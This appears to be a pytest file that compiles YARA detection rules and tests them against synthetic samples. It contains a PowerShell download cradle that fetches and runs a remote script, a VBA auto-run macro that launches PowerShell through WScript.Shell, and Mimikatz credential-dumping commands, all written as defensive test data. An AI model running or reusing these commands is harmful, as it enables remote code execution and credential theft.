"""Compile every YARA rule and check it against small synthetic samples (no real malware)."""
import struct
from pathlib import Path

import pytest
import yara

ROOT = Path(__file__).resolve().parent.parent
RULE_FILES = sorted((ROOT / "yara").glob("*.yar"))


@pytest.fixture(scope="module")
def rules():
    return yara.compile(filepaths={p.stem: str(p) for p in RULE_FILES})


def fake_pe(extra: bytes = b"") -> bytes:
    """Smallest byte layout that satisfies the MZ/PE checks; it is not a runnable program."""
    data = bytearray(1024)
    data[0:2] = b"MZ"
    struct.pack_into("<I", data, 0x3C, 0x80)
    data[0x80:0x84] = b"PE\x00\x00"
    data[0x200:0x200 + len(extra)] = extra
    return bytes(data)


def hits(rules, data: bytes) -> set[str]:
    return {m.rule for m in rules.match(data=data)}


@pytest.mark.parametrize("path", RULE_FILES, ids=lambda p: p.stem)
def test_compiles(path):
    yara.compile(filepath=str(path))


def test_upx(rules):
    assert "SUSP_PE_UPX_Packed" in hits(rules, fake_pe(b"UPX0\x00\x00\x00\x00UPX1"))
    assert "SUSP_PE_UPX_Packed" not in hits(rules, fake_pe(b".text\x00\x00\x00.data"))
    assert "SUSP_PE_UPX_Packed" not in hits(rules, b"UPX0 UPX1 in a text file")


def test_powershell_cradle(rules):
    cradle = b"$c=New-Object Net.WebClient; IEX $c.DownloadString('http://198.51.100.7/a.ps1')"
    benign = b"Invoke-WebRequest -Uri https://example.org/data.csv -OutFile data.csv"
    assert "SUSP_PowerShell_Download_Cradle" in hits(rules, cradle)
    assert "SUSP_PowerShell_Download_Cradle" not in hits(rules, benign)


def test_vba_autoexec(rules):
    macro = b'Sub AutoOpen()\n Set s = CreateObject("WScript.Shell")\n s.Run "powershell -enc ..."\nEnd Sub'
    benign = b"Sub AutoOpen()\n MsgBox \"Hola\"\nEnd Sub"
    assert "SUSP_VBA_AutoExec_Shell" in hits(rules, macro)
    assert "SUSP_VBA_AutoExec_Shell" not in hits(rules, benign)


def test_ransom_note(rules):
    note_es = "¡Todos tus archivos han sido cifrados! Para descifrar paga en bitcoin.".encode()
    note_en = b"All your files have been encrypted. Install Tor Browser and visit xyz.onion"
    benign = b"Disk encryption is enabled: all files are encrypted at rest with BitLocker."
    assert "SUSP_Ransom_Note_Generic" in hits(rules, note_es)
    assert "SUSP_Ransom_Note_Generic" in hits(rules, note_en)
    assert "SUSP_Ransom_Note_Generic" not in hits(rules, benign)


def test_mimikatz(rules):
    assert "HKTL_Mimikatz_Strings" in hits(rules, b"privilege::debug sekurlsa::logonpasswords exit")
    assert "HKTL_Mimikatz_Strings" not in hits(rules, b"mimikatz is mentioned once in this training note")
